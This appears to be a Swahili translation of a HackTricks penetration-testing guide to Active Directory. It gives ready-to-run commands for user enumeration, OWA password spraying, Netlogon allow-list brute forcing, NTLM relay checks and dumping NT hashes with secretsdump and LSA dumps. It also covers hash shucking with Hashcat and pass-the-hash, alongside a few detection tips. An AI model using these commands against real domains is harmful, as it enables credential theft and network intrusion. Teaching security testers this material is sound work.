# <span class="translation-source-anchor" id="active-directory-methodology"></span>Mbinu ya Active Directory

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Muhtasari wa msingi

**Active Directory** ni teknolojia ya msingi inayowezesha **wasimamizi wa mtandao** kuunda na kudhibiti kwa ufanisi **vikoa**, **watumiaji** na **vitu** ndani ya mtandao. Imeundwa ili kupanuka, na kurahisisha kupanga idadi kubwa ya watumiaji katika **vikundi** na **vikundi vidogo** vinavyoweza kudhibitiwa, huku ikidhibiti **haki za ufikiaji** katika viwango mbalimbali.

Muundo wa **Active Directory** una tabaka tatu kuu: **vikoa**, **miti** na **misitu**. **Kikoa** kinajumuisha mkusanyiko wa vitu, kama vile **watumiaji** au **vifaa**, vinavyotumia hifadhidata moja. **Miti** ni vikundi vya vikoa hivi vilivyounganishwa kwa muundo wa pamoja, na **msitu** ni mkusanyiko wa miti mingi, iliyounganishwa kupitia **uhusiano wa uaminifu**, na kuunda tabaka la juu kabisa la muundo wa shirika. **Ufikiaji** na **haki za mawasiliano** mahususi zinaweza kuwekwa katika kila moja ya viwango hivi.

Dhana kuu ndani ya **Active Directory** ni pamoja na:

1. **Saraka** – Huhifadhi taarifa zote zinazohusu vitu vya Active Directory.
2. **Kitu** – Humaanisha huluki zilizo ndani ya saraka, ikiwa ni pamoja na **watumiaji**, **vikundi** au **folda zinazoshirikiwa**.
3. **Kikoa** – Hutumika kama kontena la vitu vya saraka; vikoa vingi vinaweza kuwepo ndani ya **msitu**, kila kimoja kikiwa na mkusanyiko wake wa vitu.
4. **Mti** – Kikundi cha vikoa vinavyoshiriki kikoa kimoja cha msingi.
5. **Msitu** – Kilele cha muundo wa shirika katika Active Directory, kinachoundwa na miti kadhaa yenye **uhusiano wa uaminifu** miongoni mwao.

**Active Directory Domain Services (AD DS)** inajumuisha huduma mbalimbali muhimu kwa usimamizi wa kati na mawasiliano ndani ya mtandao. Huduma hizi ni pamoja na:

1. **Huduma za Vikoa** – Huweka data katika hifadhi ya kati na kudhibiti mwingiliano kati ya **watumiaji** na **vikoa**, ikijumuisha utendaji wa **uthibitishaji** na **utafutaji** .
2. **Huduma za Vyeti** – Husimamia uundaji, usambazaji na udhibiti wa **vyeti vya kidijitali** vilivyo salama.
3. **Huduma za Saraka Nyepesi** – Husaidia programu zinazotumia saraka kupitia **itifaki ya LDAP**.
4. **Huduma za Shirikisho la Saraka** – Hutoa uwezo wa **kuingia mara moja** ili kuthibitisha watumiaji katika programu nyingi za wavuti ndani ya kipindi kimoja.
5. **Usimamizi wa Haki** – Husaidia kulinda nyenzo zenye hakimiliki kwa kudhibiti usambazaji na matumizi yake yasiyoidhinishwa.
6. **Huduma ya DNS** – Ni muhimu kwa utatuzi wa **majina ya vikoa**.

Kwa maelezo zaidi, angalia: [**TechTerms - Ufafanuzi wa Active Directory**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Uthibitishaji wa Kerberos**

Ili kujifunza jinsi ya **kushambulia AD** , unahitaji **kuelewa** vizuri sana **mchakato wa uthibitishaji wa Kerberos**.\
[**Soma ukurasa huu ikiwa bado hujui jinsi inavyofanya kazi.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>Karatasi ya Muhtasari

Unaweza kuchukua mengi hadi [https://wadcoms.github.io/](https://wadcoms.github.io) ili kupata muhtasari wa haraka wa amri unazoweza kutumia kuorodhesha/kutumia vibaya AD.

> [!WARNING]
> Mawasiliano ya Kerberos kwa kawaida **yanahitaji jina la kikoa lililohitimu kikamilifu (FQDN)** ili mteja apate tiketi ya SPN sahihi. Kufikia mashine kwa kutumia anwani ya IP kwa kawaida husababisha kutumia NTLM badala ya Kerberos.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Upelelezi wa Active Directory (bila vitambulisho/sesheni)

Ikiwa unaweza kufikia mazingira ya AD pekee lakini huna vitambulisho/sesheni zozote, unaweza:

- **Fanya majaribio ya kupenya mtandao:**
  - Changanua mtandao, tafuta mashine na milango iliyo wazi, kisha ujaribu **kutumia udhaifu vibaya** au **kutoa vitambulisho** kutoka humo (kwa mfano, [printa zinaweza kuwa malengo ya kuvutia sana](ad-information-in-printers.md)).
  - Kuchunguza DNS kunaweza kutoa taarifa kuhusu seva muhimu katika kikoa, kama vile za wavuti, printa, ushiriki wa faili, VPN, media, n.k.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Angalia [**Mbinu ya Jumla ya Majaribio ya Kupenya**](../../generic-methodologies-and-resources/pentesting-methodology.md) ili kupata maelezo zaidi kuhusu jinsi ya kufanya hivi.
- **Angalia kama huduma za SMB zina ufikiaji usio na nenosiri au wa Mgeni** (hili halitafanya kazi kwenye matoleo ya kisasa ya Windows):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - Mwongozo wa kina zaidi kuhusu jinsi ya kuchunguza seva ya SMB unapatikana hapa:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **Chunguza LDAP**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - Mwongozo wa kina zaidi kuhusu jinsi ya kuchunguza LDAP unapatikana hapa (zingatia **hasa ufikiaji usiojulikana**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Chafua mtandao**
  - Kusanya vitambulisho kwa [**kuiga huduma kwa kutumia Responder**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - Fikia mashine kwa [**kutumia vibaya shambulio la relay**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)
  - Kusanya vitambulisho kwa **kufichua** [**huduma ghushi za UPnP kwa kutumia evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - Toa majina ya watumiaji/majina kutoka kwenye nyaraka za ndani, mitandao ya kijamii na huduma (hasa za wavuti) ndani ya mazingira ya kikoa, na pia kutoka kwenye vyanzo vinavyopatikana kwa umma.
  - Ukipata majina kamili ya wafanyakazi wa kampuni, unaweza kujaribu **miundo mbalimbali ya majina ya watumiaji ya AD (**[**soma hili**](https://activedirectorypro.com/active-directory-user-naming-convention/)). Miundo inayotumika zaidi ni: _JinaLaFamilia_, _Jina.JinaLaFamilia_, _JinFam_ (herufi 3 za kila moja), _Jin.Fam_, _HerufiYaKwanzaJinaLaFamilia_, _HerufiYaKwanza.JinaLaFamilia_, _JinaLaFamiliaJina_, _JinaLaFamilia.Jina_, _JinaLaFamiliaHerufiYaKwanza_, _JinaLaFamilia.HerufiYaKwanza_, _herufi 3 za nasibu na nambari 3 za nasibu_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Uhesabuji wa majina ya watumiaji

- **Uhesabuji fiche wa SMB/LDAP bila uthibitishaji:** Angalia kurasa za [**majaribio ya kupenya ya SMB**](../../network-services-pentesting/pentesting-smb/index.html) na [**majaribio ya kupenya ya LDAP**](../../network-services-pentesting/pentesting-ldap.md).
- **Uhesabuji wa Kerbrute**: **Jina la mtumiaji lisilo sahihi linapoombwa** , seva itajibu kwa kutumia msimbo wa **hitilafu ya Kerberos** _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_, hivyo kutuwezesha kubaini kuwa jina la mtumiaji halikuwa sahihi. **Majina sahihi ya watumiaji** yatasababisha jibu lenye **TGT katika AS-REP** au hitilafu _KRB5KDC_ERR_PREAUTH_REQUIRED_, kuashiria kuwa mtumiaji anahitajika kutekeleza uthibitishaji wa awali.
- **Hakuna uthibitishaji dhidi ya MS-NRPC**: Kutumia auth-level = 1 (Hakuna uthibitishaji) dhidi ya kiolesura cha MS-NRPC (Netlogon) kwenye vidhibiti vya kikoa. Mbinu hii huita chaguo la kukokotoa `DsrGetDcNameEx2` baada ya kuunganisha kwenye kiolesura cha MS-NRPC ili kuangalia kama mtumiaji au kompyuta ipo bila kutumia kitambulisho chochote. Zana ya [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) hutekeleza aina hii ya uhesabuji. Utafiti huo unapatikana [hapa](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **Seva ya OWA (Outlook Web Access)**

Ukipata mojawapo ya seva hizi kwenye mtandao, unaweza pia **kuhesabu watumiaji dhidi yake**. Kwa mfano, unaweza kutumia zana ya [**MailSniper**](https://github.com/dafthack/MailSniper):

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Unaweza kupata orodha za majina ya watumiaji katika [**hazina hii ya github**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) na hii nyingine ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)).
>
> Hata hivyo, unapaswa kuwa na **majina ya watu wanaofanya kazi katika kampuni** kutokana na hatua ya upelelezi ambayo ulipaswa kuwa umefanya kabla ya hapa. Ukiwa na jina na ukoo, unaweza kutumia hati ya [**namemash.py**](https://gist.github.com/superkojiman/11076951) kutengeneza majina ya watumiaji yanayoweza kuwa sahihi.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Matumizi mabaya ya orodha ya kuruhusu ya chaneli dhaifu ya Netlogon (Onelogon)

Hata baada ya **Zerologon** kurekebishwa kwenye DC, akaunti zilizoidhinishwa waziwazi kwenye orodha ya kuruhusu bado zinaweza kukabiliwa na **tabia ya zamani/hatari ya chaneli salama ya Netlogon**. Mpangilio hatari ni GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** au thamani inayolingana ya sajili **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Thamani hiyo ni **kifafanuzi cha usalama cha SDDL** (tazama [Vifafanuzi vya Usalama](security-descriptors.md)). Akaunti au kikundi chochote kilichopewa ACE husika katika DACL kinaweza kulengwa. Kwa mfano, `O:BAG:BAD:(A;;RC;;;WD)` huweka **Kila mtu** kwenye orodha ya kuruhusu.

Mtiririko wa kazi wa opereta:

1. **Tambua wahusika wakuu walio kwenye orodha ya kuruhusu** kwa kuangalia **SYSVOL/GPO** na **sajili ya DC inayotumika**.
2. **Tafsiri SID** zilizopatikana kwenye SDDL kuwa watumiaji/kompyuta halisi za AD, na uzipe kipaumbele **akaunti za mashine za DC**, **akaunti za uaminifu** na mashine nyingine zenye haki za juu.
3. Jaribu mara kwa mara **uthibitishaji wa MS-NRPC / Netlogon** ukitumia akaunti iliyo kwenye orodha ya kuruhusu.
4. Baada ya kubahatisha kwa mafanikio, tumia vibaya **uwekaji wa nenosiri la Netlogon** ili kuweka upya nenosiri la akaunti lengwa (PoC ya umma huiweka kuwa mfuatano tupu).<sup>[[9]](#references)[[10]](#references)</sup>

Mifano ya haraka ya uchunguzi / maabara kutoka kwenye kifaa cha umma:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- **Kichanganuzi** ni muhimu kwa sababu orodha ya kuruhusu inayotumika inaweza kuwepo kwenye **SYSVOL**, kwenye **sajili**, au katika vyote viwili.
- Njia ya unyonyaji yenyewe ni muhimu kwa sababu **haihitaji ruhusa za Msimamizi wa Kikoa** mara tu akaunti iliyo hatarini inapotambuliwa.
- Kudhibiti **akaunti ya mashine ya Kidhibiti Kikoa** kama vile `DC$` ni hatari hasa kwa sababu kuweka upya nenosiri hilo kunaweza kufungua moja kwa moja njia pana zaidi za **kutwaa AD** .
- **Uwezekano wa mashambulizi ya kubahatisha kwa nguvu ghafi** hutegemea hali: kifaa cha umma kinaeleza mbinu ya kukutana katikati, shambulizi la kubahatisha la **biti 24** ikiwa akaunti nyingine ya kompyuta inapatikana, na matoleo ya polepole zaidi ya **biti 32** .

Vidokezo vya ugunduzi / uimarishaji wa usalama:

- Kagua sera ya orodha ya ruhusa na uondoe kila kitu isipokuwa vighairi vya muda vya uoanifu vinavyohitajika waziwazi.
- Fuatilia matukio ya DC ya **Mfumo** **5827/5828/5829/5830/5831** ili kugundua miunganisho ya Netlogon iliyo hatarini inapokataliwa, kugunduliwa au kuruhusiwa waziwazi na sera.
- Chukulia akaunti katika `VulnerableChannelAllowList` kuwa **za hatari kubwa** hadi utegemezi wa mifumo ya zamani utakapoondolewa.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Kujua jina moja au majina kadhaa ya watumiaji

Sawa, kwa hiyo tayari unajua jina halali la mtumiaji lakini huna manenosiri... Basi jaribu:

- [**ASREPRoast**](asreproast.md): Ikiwa mtumiaji **hana** sifa ya _DONT_REQ_PREAUTH_ , unaweza **kuomba ujumbe wa AS_REP** kwa mtumiaji huyo, ambao utakuwa na data fulani iliyosimbwa kwa njia fiche kwa kutumia matokeo ya mabadiliko ya nenosiri la mtumiaji.
- [**Kunyunyizia manenosiri**](password-spraying.md): Hebu tujaribu **manenosiri yanayotumiwa sana** kwa kila mtumiaji aliyegunduliwa; huenda kuna mtumiaji anayetumia nenosiri dhaifu (zingatia sera ya nenosiri!).
  - Kumbuka kwamba unaweza pia **kujaribu manenosiri kwenye seva za OWA** ili kujaribu kupata ufikiaji wa seva za barua pepe za watumiaji.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>Sumu ya LLMNR/NBT-NS

Huenda ukaweza **kupata** **hashi** za changamoto na kuzivunja kwa **kutia sumu** kwenye baadhi ya itifaki za **mtandao**:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Uelekezaji upya wa NTLM

Uhesabuji wa Active Directory hutoa majina ya watumiaji, vitambulisho vya barua pepe na mifumo ya majina, wapangishaji wanaoweza kulengwa, na huduma zinazoweza kushawishiwa kuthibitisha utambulisho. Tumia muktadha huo kutambua [**mashambulizi ya relay**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) ya NTLM yanayowezekana na njia zinazoweza kuingia kwenye mazingira ya AD.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>Ukaguzi wa upelelezi na hali ya relay unaoendeshwa na nafasi za kazi za NetExec

- Tumia **nafasi za kazi za `nxcdb`** kuhifadhi hali ya upelelezi wa AD kwa kila kazi: `workspace create <name>` huunda hifadhidata za SQLite za kila itifaki chini ya `~/.nxc/workspaces/<name>` (smb/mssql/winrm/ldap/n.k.). Badili mwonekano kwa kutumia `proto smb|mssql|winrm` na orodhesha siri zilizokusanywa kwa kutumia `creds`. Futa mwenyewe data nyeti ukimaliza: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- Ugunduzi wa haraka wa mtandao mdogo kwa kutumia **`netexec smb <cidr>`** huonyesha **kikoa**, **muundo wa mfumo wa uendeshaji**, **mahitaji ya kusaini SMB**, na **uthibitishaji tupu**. Wanachama wanaoonyesha `(signing:False)` wako **hatarini kwa mashambulizi ya relay**, ilhali vidhibiti vya kikoa mara nyingi huhitaji usainishaji.
- Tengeneza **majina ya wapangishi katika /etc/hosts** moja kwa moja kutoka kwa matokeo ya NetExec ili kurahisisha ulengaji:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- Wakati **upitishaji wa SMB hadi kwa DC umezuiwa** na usainishaji, bado chunguza hali ya **LDAP** : `netexec ldap <dc>` huonyesha `(signing:None)` / ufungamanishaji dhaifu wa chaneli. DC inayohitaji usainishaji wa SMB lakini ikiwa na usainishaji wa LDAP uliozimwa bado ni shabaha inayofaa ya **upitishaji hadi LDAP** kwa matumizi mabaya kama **RBCD isiyo na SPN**.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>Uvujaji wa vitambulisho kutoka kwa vichapishi upande wa mteja → uthibitishaji wa vitambulisho vya kikoa kwa wingi

- Kiolesura cha vichapishi/tovuti wakati mwingine **hupachika manenosiri ya msimamizi yaliyofichwa katika HTML**. Kuangalia msimbo chanzo/zana za wasanidi kunaweza kufichua maandishi wazi (kwa mfano, `<input value="<password>">`), na hivyo kuruhusu ufikiaji wa uthibitishaji wa Basic kwenye hazina za uchanganuzi/uchapishaji.
- Kazi za uchapishaji zilizorejeshwa zinaweza kuwa na **nyaraka za maandishi wazi za kuwakaribisha wafanyakazi** zenye manenosiri ya kila mtumiaji. Hakikisha jozi zimepangiliwa wakati wa majaribio:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>Kuiba Vitambulisho vya NTLM

Ikiwa unaweza **kufikia kompyuta au hifadhi nyingine za faili** kwa kutumia **mtumiaji asiye na akaunti au mgeni** , unaweza **kuweka faili** (kama faili ya SCF) ambazo zikifikiwa kwa namna fulani zita<t**anzisha uthibitishaji wa NTLM dhidi yako** ili uweze **kuiba** **changamoto ya NTLM** ili kuibomoa:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Mashambulizi ya Hash Shucking na NT-Candidate

**Hash shucking** huchukulia kila heshi ya NT uliyonayo kuwa nenosiri linaloweza kutumika kwa fomati nyingine zilizo polepole zaidi, ambazo nyenzo zake muhimu hutokana moja kwa moja na heshi ya NT. Badala ya kujaribu kwa nguvu manenosiri marefu katika tiketi za Kerberos RC4, changamoto za NetNTLM au vitambulisho vilivyohifadhiwa kwenye akiba, unaingiza heshi za NT katika modi za NT-candidate za Hashcat na kuiacha ithibitishe matumizi tena ya nenosiri bila kujua kamwe nenosiri lililo wazi. Hili huwa na nguvu hasa baada ya kuvunja usalama wa kikoa, ambapo unaweza kukusanya maelfu ya heshi za NT za sasa na za zamani.<sup>[[5]](#references)</sup>

Tumia shucking wakati:

- Una mkusanyiko wa heshi za NT kutoka DCSync, utupaji wa SAM/SECURITY au hifadhi za vitambulisho na unahitaji kupima matumizi tena katika vikoa/misitu mingine.
- Unanasa data ya Kerberos inayotumia RC4 (`$krb5tgs$23$`, `$krb5asrep$23$`), majibu ya NetNTLM au data ya DCC/DCC2.
- Unataka kuthibitisha haraka matumizi tena ya manenosiri marefu yasiyoweza kubomolewa na kuhamia mara moja kwa kutumia Pass-the-Hash.

Mbinu hii **haifanyi kazi** dhidi ya aina za usimbaji fiche ambazo funguo zake si heshi ya NT (kwa mfano, Kerberos etype 17/18 AES). Ikiwa kikoa kinalazimisha matumizi ya AES pekee, lazima urudi kwenye modi za kawaida za nenosiri.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>Kuunda mkusanyiko wa heshi za NT

- **DCSync/NTDS** – Tumia `secretsdump.py` pamoja na historia ili kupata seti kubwa iwezekanavyo ya heshi za NT (na thamani zake za awali):

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  Maingizo ya historia huongeza kwa kiasi kikubwa wigo wa wagombea kwa sababu Microsoft inaweza kuhifadhi hadi heshi 24 za awali kwa kila akaunti. Kwa njia zaidi za kukusanya siri za NTDS, tazama:

{{#ref}}
dcsync.md
{{#endref}}

- **Utupaji wa akiba ya vituo vya mwisho** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (au `lsadump::sam /patch` ya Mimikatz) hutoa data ya ndani ya SAM/SECURITY na kumbukumbu za kuingia za kikoa zilizowekwa kwenye akiba (DCC/DCC2). Ondoa nakala rudufu na uongeze heshi hizo kwenye orodha ileile ya `nt_candidates.txt`.
- **Fuatilia metadata** – Hifadhi jina la mtumiaji/kikoa kilichotoa kila heshi (hata kama orodha ya maneno ina hex pekee). Heshi zinazolingana hukuonyesha mara moja ni akaunti gani inayotumia tena nenosiri baada ya Hashcat kuonyesha nenosiri mshindi.
- Pendelea wagombea kutoka msitu uleule au msitu unaoaminika; hilo huongeza uwezekano wa kupata zinazofanana wakati wa shucking.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Modi za wagombea wa NT katika Hashcat

| Aina ya heshi                                | Modi ya nenosiri | Modi ya mgombea wa NT |
| ---------------------------------------- | ------------- | ----------------- |
| Vitambulisho Vilivyohifadhiwa kwenye Kikoa (DCC)          | 1100          | 31500             |
| Vitambulisho Vilivyohifadhiwa kwenye Kikoa 2 (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Kerberos 5 etype 23 AS-REQ Uthibitishaji wa awali      | 7500          | _N/A_             |
| Kerberos 5 etype 23 TGS-REP (uvunaji wa Kerberos) | 13100         | 35300             |
| Jibu la AS-REP la aina ya usimbaji fiche 23 ya Kerberos 5               | 18200         | 35400             |

Notes:

- Ingizo za wagombea wa NT **lazima zibaki heshi ghafi za NT zenye herufi 32 za heksadesimali**. Zima injini za kanuni (usiweke `-r`, wala modi mseto) kwa sababu ubadilishaji huharibu nyenzo muhimu za ufunguo wa mgombea.
- Modi hizi si za kasi zaidi kiasili, lakini nafasi ya funguo ya NTLM (~30,000 MH/s kwenye M3 Max) ni ya kasi takriban mara 100 kuliko Kerberos RC4 (~300 MH/s). Kujaribu orodha teule ya NT ni nafuu zaidi sana kuliko kuchunguza nafasi nzima ya manenosiri katika umbizo la polepole.
- Tumia kila mara **toleo la hivi karibuni la Hashcat** (`git clone https://github.com/hashcat/hashcat && make install`) kwa sababu modi 31500/31600/35300/35400 zilitolewa hivi karibuni.<sup>[[7]](#references)</sup>
- Kwa sasa hakuna modi ya NT ya AS-REQ Pre-Auth, na aina za AES (19600/19700) zinahitaji nenosiri la maandishi wazi kwa sababu funguo zake hutokana na manenosiri ya UTF-16LE kupitia PBKDF2, si kutoka kwenye heshi ghafi za NT.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Mfano – Kerberoast RC4 (modi 35300)

1. Nasa TGS ya RC4 kwa SPN lengwa ukitumia mtumiaji mwenye haki chache (angalia ukurasa wa Kerberoast kwa maelezo):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Fungua tiketi kwa kutumia orodha yako ya NT:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat hukokotoa ufunguo wa RC4 kutoka kwa kila mgombea wa NT na kuthibitisha blob ya `$krb5tgs$23$...`. Ulinganifu unathibitisha kuwa akaunti ya huduma inatumia mojawapo ya heshi zako za NT zilizopo.

3. Badili mara moja utumie PtH:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   Ukipenda, unaweza kurejesha maandishi wazi baadaye kwa kutumia `hashcat -m 1000 <matched_hash> wordlists/` ikihitajika.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Mfano – Vitambulisho vilivyohifadhiwa (modi 31600)

1. Tupa kumbukumbu za kuingia zilizohifadhiwa kutoka kwenye kituo cha kazi kilichoathiriwa:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. Nakili mstari wa DCC2 wa mtumiaji husika wa kikoa kwenye `dcc2_highpriv.txt` kisha uufungue:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. Mechi iliyofanikiwa hutoa heshi ya NT ambayo tayari inajulikana kwenye orodha yako, na kuthibitisha kuwa mtumiaji aliyehifadhiwa kwenye akiba anatumia tena nenosiri. Itumie moja kwa moja kwa PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) au ifanyie mashambulizi ya kikatili katika hali ya haraka ya NTLM ili kurejesha mfuatano huo.

Mtiririko huohuo kabisa unatumika kwa majibu ya changamoto ya NetNTLM (`-m 27000/27100`) na DCC (`-m 31500`). Mechi ikishapatikana, unaweza kuanzisha relay, PtH ya SMB/WMI/WinRM, au kufanya tena udukuzi wa heshi ya NT kwa kutumia masks/rules nje ya mtandao.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Kuhesabu Active Directory KWA kutumia vitambulisho vya kuingia/kikao

Kwa awamu hii unahitaji kuwa **umepata vitambulisho vya kuingia au kikao cha akaunti halali ya kikoa.** Ikiwa una vitambulisho halali au shell kama mtumiaji wa kikoa, **kumbuka kwamba chaguo zilizotajwa awali bado zinaweza kutumika kuhatarisha watumiaji wengine**.

Kabla ya kuanza kuhesabu kwa kutumia uthibitishaji, elewa **tatizo la Kerberos la kuruka mara mbili**.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Uchunguzi

Kuhatarisha akaunti ni **hatua kuu kuelekea kutathmini kikoa**, kwa sababu huwezesha **kuhesabu Active Directory** kwa kutumia uthibitishaji:

Kuhusu [**ASREPRoast**](asreproast.md), sasa unaweza kupata kila mtumiaji anayeweza kuwa hatarini, na kuhusu [**unyunyiziaji wa nenosiri**](password-spraying.md), unaweza kupata **orodha ya majina yote ya watumiaji** na kujaribu nenosiri la akaunti iliyoathiriwa, manenosiri tupu na manenosiri mapya yanayoonekana kuahidi.

- Unaweza kutumia [**CMD kufanya uchunguzi wa awali**](../basic-cmd-for-pentesters.md#domain-info)
- Unaweza pia kutumia [**PowerShell kufanya uchunguzi wa awali**](../basic-powershell-for-pentesters/index.html), ambao hautaonekana kirahisi
- Unaweza pia [**kutumia powerview**](../basic-powershell-for-pentesters/powerview.md) ili kutoa maelezo ya kina zaidi
- Zana nyingine bora ya uchunguzi wa awali katika Active Directory ni [**BloodHound**](bloodhound.md). **Haijifichi vizuri** (kutegemea mbinu za ukusanyaji unazotumia), lakini **ikiwa hilo halikusumbui** , unapaswa kabisa kuijaribu. Tafuta watumiaji wanaoweza kutumia RDP, tafuta njia za kufikia vikundi vingine, n.k.
  - **Zana nyingine za kiotomatiki za kuorodhesha AD ni:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- [**Rekodi za DNS za AD**](ad-dns-records.md), kwa kuwa zinaweza kuwa na taarifa muhimu.
- **Zana yenye kiolesura cha picha** unayoweza kutumia kuhesabu saraka ni **AdExplorer.exe** kutoka kwenye **kifurushi cha SysInternal** .
